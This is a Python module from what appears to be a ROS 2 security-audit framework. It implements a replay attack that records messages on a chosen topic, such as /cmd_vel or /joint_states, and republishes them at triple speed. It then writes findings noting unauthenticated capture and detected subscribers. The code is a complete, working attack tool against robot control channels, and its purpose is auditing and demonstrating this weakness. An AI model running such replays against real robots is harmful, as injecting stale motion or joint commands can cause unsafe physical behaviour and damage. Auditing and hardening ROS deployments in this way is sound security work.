"""
ros_replay_attack: Record messages from a ROS 2 topic and replay them at a specified rate
sped up, reversed, or delayed to demonstrate replay vulnerability.

Useful for: /cmd_vel (motion), /joint_states (manipulator), mission topics.
"""
from __future__ import annotations

import json
import os
import time

from rosario_contracts import AttackModule, AuditReportSchema, Finding, Severity, TargetParams


def _build_node_classes():
    """Define _RecorderNode/_ReplayNode lazily (requires rclpy)."""
    from rclpy.node import Node
    from rosidl_runtime_py.utilities import get_message

    class _RecorderNode(Node):
        def __init__(self, topic: str, msg_type_str: str, max_messages: int = 200):
            super().__init__("rosario_replay_recorder")
            self.recorded: list[tuple[float, object]] = []
            self.max_messages = max_messages

            msg_class = get_message(msg_type_str)
            self.create_subscription(msg_class, topic, self._cb, 10)
            self.msg_class = msg_class

        def _cb(self, msg) -> None:
            if len(self.recorded) < self.max_messages:
                self.recorded.append((time.time(), msg))

    class _ReplayNode(Node):
        def __init__(self, topic: str, msg_class, qos_depth: int = 10):
            super().__init__("rosario_replay_injector")
            self.pub = self.create_publisher(msg_class, topic, qos_depth)
            self.count = 0

        def publish(self, msg) -> None:
            self.pub.publish(msg)
            self.count += 1

    return _RecorderNode, _ReplayNode


class RosReplayAttackModule(AttackModule):
    MODULE_NAME = "ros_replay_attack"
    ROS_VERSION = "2"
    PHASE = "exploit"
    DEFAULT_DURATION = 30
    DESCRIPTION = "Record and replay ROS 2 messages; report visible subscribers without verifying processing."
    REQUIRED_PARAMS = ["topic", "message_type"]
    OPTIONAL_PARAMS = ["duration_seconds"]

    def validate_params(self, params: TargetParams) -> None:
        if not params.topic:
            raise ValueError("Required parameter 'topic'")
        if not params.message_type:
            raise ValueError("Required parameter 'message_type'")

    def run(self, params: TargetParams) -> AuditReportSchema:
        import rclpy

        os.environ["ROS_DOMAIN_ID"] = str(int(params.ros_domain_id))

        topic = params.topic
        msg_type_str = params.message_type
        # 3s minimum: with a low duration_seconds value (e.g. 5s → record_seconds=2s
        # without this floor), the recording window may be shorter than
        # the publisher's own period — /chatter in the lab publishes at ~1 Hz,
        # so 2s gives only 1–2 chances, and even minimal discovery jitter
        # is enough to record 0 messages. 3s covers several cycles even at 1 Hz
        # with margin.
        record_seconds = max(3, min(params.duration_seconds // 2, 15))
        replay_speed = 3.0  # 3x faster

        self.log.info(f"Recording topic {topic} ({msg_type_str}) for {record_seconds}s...")

        findings: list[Finding] = []
        evidence = {
            "topic": topic,
            "message_type": msg_type_str,
            "recorded_count": 0,
            "record_duration_seconds": record_seconds,
            "replay_speed": replay_speed,
            "replayed_count": 0,
        }

        recorded: list = []
        msg_class = None
        replayed_count = 0
        max_subs = 0

        rclpy.init()
        _RecorderNode, _ReplayNode = _build_node_classes()
        try:
            recorder = _RecorderNode(topic, msg_type_str)

            # Wait for DDS discovery to match a publisher BEFORE
            # start the recording countdown — without this, with
            # low duration_seconds (record_seconds = duration_seconds // 2,
            # e.g. 2s), discovery (SPDP/SEDP) may consume the entire
            # window and record 0 messages even if the topic is publishing
            # actively. 3s cap — if no one appears during that
            # time, continue as usual (the rest of the module already treats "0
            # recorded" as a valid INFO result, not an error).
            discovery_deadline = time.time() + 3.0
            while recorder.count_publishers(topic) == 0 and time.time() < discovery_deadline:
                rclpy.spin_once(recorder, timeout_sec=0.1)

            start = time.time()
            last_pct = -5
            # Phase 1: recording (0% → 50%)
            while time.time() - start < record_seconds:
                rclpy.spin_once(recorder, timeout_sec=0.1)
                elapsed = time.time() - start
                pct = int(100 * elapsed / max(record_seconds, 1))
                if pct - last_pct >= 5:
                    # Map 0–100% → 0–50% of total progress (phase 1 of 2)
                    self.log.progress(
                        0.5 * elapsed / record_seconds,
                        f"recording · {len(recorder.recorded)} messages",
                    )
                    last_pct = pct
            recorded = list(recorder.recorded)
            msg_class = recorder.msg_class
            recorder.destroy_node()
            self.log.progress(0.5, "starting replay")

            self.log.info(f"Recorded {len(recorded)} messages")
            evidence["recorded_count"] = len(recorded)

            if recorded:
                # Successful recording finding
                findings.append(
                    Finding(
                        title=f"Topic {topic} recorded: {len(recorded)} messages",
                        description=f"Recorded {len(recorded)} messages from topic '{topic}' without authentication. "
                                    f"Any node in the domain can capture the entire stream.",
                        evidence=f"type: {msg_type_str}, duration: {record_seconds}s",
                        severity=Severity.HIGH,
                    )
                )

                # Replay at accelerated speed
                self.log.warning(f"[REPLAY] Republishing {len(recorded)} messages at {replay_speed}x...")
                replayer = _ReplayNode(topic, msg_class)

                if len(recorded) > 1:
                    base_time = recorded[0][0]
                    replay_start = time.time()
                    total = len(recorded)
                    last_step = 0
                    for idx, (ts, msg) in enumerate(recorded):
                        target_elapsed = (ts - base_time) / replay_speed
                        actual_elapsed = time.time() - replay_start
                        wait = target_elapsed - actual_elapsed
                        if wait > 0:
                            time.sleep(wait)
                        replayer.publish(msg)
                        rclpy.spin_once(replayer, timeout_sec=0.0)
                        max_subs = max(max_subs, replayer.pub.get_subscription_count())
                        # Phase 2: replay (50% → 100%)
                        step = (idx + 1) * 20 // total
                        if step > last_step:
                            self.log.progress(0.5 + 0.5 * (idx + 1) / total, f"replay · {idx+1}/{total}")
                            last_step = step
                else:
                    replayer.publish(recorded[0][1])
                    rclpy.spin_once(replayer, timeout_sec=0.0)
                    max_subs = replayer.pub.get_subscription_count()

                replayed_count = replayer.count
                self.log.progress(1.0, "finished")
                replayer.destroy_node()
        finally:
            rclpy.shutdown()

        evidence["replayed_count"] = replayed_count
        evidence["max_subscribers_observed"] = max_subs

        if not recorded:
            findings.append(
                Finding(
                    title=f"No messages were received on {topic}",
                    description="The topic has no active publishers or emitted no messages during the recording period.",
                    evidence=f"topic={topic}, duration={record_seconds}s",
                    severity=Severity.INFO,
                )
            )
            return AuditReportSchema(
                session_id=params.audit_session_id,
                module_name=self.MODULE_NAME,
                severity=Severity.INFO,
                summary=f"No messages were recorded on {topic}.",
                findings=findings,
                raw_output=json.dumps(evidence, indent=2),
                success=True,
            )

        self.log.warning(f"[REPLAY] {replayed_count} messages replayed on {topic}")

        # CRITICAL/confirmed only if at least one subscriber was connected during replay
        # (same gate as ros2_inject via run_publish_loop) — replay without receivers
        # demonstrates that the topic is writable, not that there is real impact.
        if max_subs > 0:
            severity = Severity.HIGH
            confidence = "likely"
            replay_desc = (
                f"Replayed {replayed_count} recorded messages at {replay_speed}x speed on "
                f"'{topic}' and detected {max_subs} connected subscriber(s). Receipt was not verified "
                "nor was any change in robot state verified."
            )
        else:
            severity = Severity.LOW
            confidence = "potential"
            replay_desc = (
                f"Replayed {replayed_count} recorded messages on '{topic}', but no "
                "subscribers were observed; this does not demonstrate remote acceptance."
            )

        findings.append(
            Finding(
                title=f"Replay attack on {topic}: {replayed_count} messages replayed"
                      + (" (subscriber detected; effect not verified)" if max_subs > 0 else " (no subscribers observed)"),
                description=replay_desc,
                evidence=f"speed={replay_speed}x, replayed={replayed_count}, max_subs={max_subs}, topic={topic}",
                severity=severity,
                confidence=confidence,
            )
        )

        self.log.success(f"Replay attack complete: {replayed_count} messages replayed")

        return AuditReportSchema(
            session_id=params.audit_session_id,
            module_name=self.MODULE_NAME,
            severity=severity,
            summary=f"Replay: recorded {len(recorded)}, replayed {replayed_count} messages on {topic} at {replay_speed}x "
                    f"({'subscriber detected; effect not verified' if max_subs > 0 else 'no subscribers observed'}).",
            findings=findings,
            raw_output=json.dumps(evidence, indent=2),
            success=True,
        )
